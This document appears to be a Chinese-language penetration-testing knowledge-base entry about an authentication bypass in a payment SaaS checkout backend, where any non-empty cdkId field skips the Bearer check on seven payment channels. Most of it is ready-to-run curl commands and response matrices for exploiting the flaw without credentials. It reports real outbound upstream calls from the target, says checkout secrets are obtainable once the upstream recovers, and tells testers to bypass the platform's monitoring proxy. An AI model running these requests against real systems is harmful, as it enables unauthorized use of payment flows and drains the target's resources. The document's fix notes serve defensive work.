# 支付 SaaS 收银台后端 cdkId 字段存在性短路 Bearer（v1 legacy + v2 invoke）

## 0. 指纹（先确认打的是同一类后端）
- 统一 JSON 信封：`{"ok":bool,"reason":"...","message":"...","meta":{"requestId":"<uuid>","instanceId":"<实例名>","version":"v2"}}`
- 未知渠道负控：`POST /api/v1/zz-nonexist-<rand>` → `404 / 170B {"ok":false,"reason":"channel-not-found","message":"unknown channel: ..."}`
- 双入口：`:8788` 为 Express 直出；`:8789` 为 nginx 前置的同一后端（前置层不修复缺陷）

## 1. 前置条件
- `:8788` HTTP 可达；只需 `Content-Type: application/json`
- 零账号 / 零 Cookie / 零 Authorization / 无需真实 CDK
- 必须 `curl --noproxy '*'` 直连；串行间隔 ≥1.2–1.6s（走 mitm 代理会改写响应或返回空体，是本类目标最大假阴性来源）
- 只发最小 payload，不要补真 token/真 CDK/金额

## 2. 核心判据（三维互不重叠）
| 请求形态 | 响应 | 含义 |
|---|---|---|
| body 无 cdkId | `401 / 152B` `{"ok":false,"reason":"unauthorized","message":"missing bearer token"}` | 鉴权门在位（基线） |
| `"cdkId":""` 或 `"cdkId":null` | `401 / 152B` | 空值不触发短路 |
| `"cdkId":"任意非空字符串"（含非法值）` | `201 / 76B` `{"ok":false,"reason":"upstream-error","message":"checkout.create: http 502"}` | **已跳过 Bearer 校验，进入 handler 并真实外呼上游** |
| `"cdkId":1 / true / [] / {} / "   "` | 同上 `201 / 76B` 逐字节同体 | 类型完全不校验 ⇒ 字段存在性短路，不是「合法 CDK 命中」 |
| 非渠道路由带 cdkId（`/_admin/v1/*`、`/api/v2/billing/*`） | `401` | 证明不是全站中间件被绕过 |

七个真资金渠道的命中形态（同一 `cdkId=ZZ-INVALID-CDK`，零 Authorization；无 cdkId 时全部 401/152B）：

| 渠道 | 带 cdkId 的响应 |
|---|---|
| paypal | 201 `upstream-error` `checkout.create: http 502` |
| upi | 201 `invalid-token-format`（已过鉴权门，进 adapter 参数校验） |
| blik | 400 `details.issues[0].path=["blikCode"]`（已进 Zod schema） |
| ideal | 201 `upstream-error` `checkout.create: http 502` |
| kakaopay | 201 `upstream-error` `checkout.create: http 502` |
| naverpay | 201 `upstream-error` `checkout.create: http 502` |
| pix | 201 `upstream-error` `checkout.create: http 502` |

## 3. 复现步骤（照抄可跑）

```bash
B=http://<host>:8788
J='Content-Type: application/json'

# 0) 负控：未知渠道 → 404 / 170B channel-not-found（必须先跑，否则会把兜底响应当成绕过）
curl -sS --noproxy '*' -X POST "$B/api/v1/zz-nonexist-$RANDOM" -H "$J" -d '{}' \
  -w '\n[%{http_code} %{size_download}]\n'

# 1) 基线：无 cdkId → 401 / 152B
curl -sS --noproxy '*' -X POST "$B/api/v1/paypal" -H "$J" \
  -d '{"payload":{"token":"AAAAAAAAAAAAAAAAAAAA"}}' -w '\n[%{http_code} %{size_download}]\n'

# 2) 核心一击：仅追加非法 cdkId → 201 / 76B
curl -sS --noproxy '*' -X POST "$B/api/v1/paypal" -H "$J" \
  -d '{"payload":{"token":"AAAAAAAAAAAAAAAAAAAA"},"cdkId":"ZZ-INVALID-CDK"}' \
  -w '\n[%{http_code} %{size_download}]\n'

# 3) 七渠道全量矩阵（零 Authorization）
for c in paypal upi blik ideal kakaopay naverpay pix; do
  echo "== $c"
  curl -sS --noproxy '*' -X POST "$B/api/v1/$c" -H "$J" \
    -d '{"payload":{"token":"AAAAAAAAAAAAAAAAAAAA"},"cdkId":"ZZ-INVALID-CDK"}' \
    -w '\n[%{http_code} %{size_download}]\n'
  sleep 1.5
done

# 4) 类型不敏感矩阵：1 / true / [] / {} / "   " 全部 201；"" 与 null 仍 401
for v in 1 true '[]' '{}' '"   "'; do
  curl -sS --noproxy '*' -X POST "$B/api/v1/paypal" -H "$J" \
    -d "{\"payload\":{\"token\":\"AAAAAAAAAAAAAAAAAAAA\"},\"cdkId\":$v}" -w ' [%{http_code}]\n'
  sleep 1.5
done

# 5) 真实外呼证据（handler 完整执行，回显上游 URL 与错误链）
curl -sS --noproxy '*' -X POST "$B/api/v1/pix-short" -H "$J" \
  -d '{"payload":{"token":"AAAAAAAAAAAAAAAAAAAA","promoId":"plus-1-month-free"},"cdkId":"CDK-ZZ-0001"}'

# 6) v2 路由族同根因（meta.version=v2）
curl -sS --noproxy '*' -X POST "$B/api/v2/channels/paypal/invoke" -H "$J" \
  -d '{"payload":{"token":"AAAAAAAAAAAAAAAAAAAA"},"cdkId":"ZZ-INVALID"}'

# 7) 阴性对照
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/_admin/v1/keys?cdkId=ZZ"
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/api/v2/billing/summary?cdkId=ZZ"
```

## 4. 真实副作用证据（决定性）
`POST /api/v1/pix-short`（带 cdkId，零 Authorization）→ `201 / 341B`，三次重复一致：

```json
{"ok":false,"reason":"checkout-failed","message":"Request returned a Syscall Error: Post \"https://chatgpt.com/backend-api/payments/checkout\": Proxy responded with non 200 code: 502 Bad Gateway StatusCode:502"}
```

即：handler 完整执行 → 目标服务器以其自身代理出口真实发起 HTTPS 上游请求 → 回显上游错误链。副作用（消耗目标上游代理池）真实发生。

v2 侧同一 payload：`201 / 189B {"ok":false,"reason":"upstream-error","message":"checkout.create: http 502","meta":{"requestId":"...","instanceId":"<实例>","version":"v2"}}`。

## 5. 影响边界（不要虚报）
- 本轮上游 `checkout.create` 固定 502（目标上游代理不可用），因此**未取得** `checkout URL / publishableKey / clientSecret / session_id`。
- 缺陷本体（鉴权短路 + handler 执行 + 真实上游外呼）已闭合；可兑现面只等上游恢复。
- 修复要点：Bearer/CDK 校验不得以「cdkId 非空」作为放行条件；修复须同时覆盖 v1 legacy router 与 v2 invoke 两条独立注册的路由族。

## 6. 与既有条目的关系（重要）
kb#27794 记录的「7 个真资金渠道在 legacy / v2 invoke / v2 stream 三族全部 401、守卫正确」**只在请求体不带 cdkId 时成立**。本条给出反例：同一批渠道只要带任意非空 cdkId 就全部离开鉴权层。两者不是重复，是同一组件的两种不同根因（前者是渠道未挂守卫，后者是守卫条件被字段存在性短路），复测时必须两种请求形态都跑。

## 7. 失败时的常见原因
1. 走了平台 mitm 代理 → 得到空体/改写体/000，误判 401 或超时。必须 `--noproxy '*'`。
2. 把 `cdkId` 写成 `""` 或 `null`（这两者仍 401，且是最容易误判的一条）。
3. 只测 v2 invoke 或只测 legacy：两条路由族独立注册，必须分别过矩阵。
4. 带真实 token/CDK 去测：会把「鉴权短路」与「业务参数校验」混在一起，证据链失效。
5. 只看状态码不看 body：201 是业务信封里的 `upstream-error`，不是成功建单；判据要同时看 `reason` 与 `message`。

## 8. 证伪条件
若带任意非空 cdkId 仍返回 401；或返回 201 但无任何上游调用迹象；或 cdkId 必须为真实合法 CDK 才放行 —— 则本条不成立。实测七渠道 × 六种非法 cdkId 全部离开鉴权层，且 pix-short 回显真实上游 502。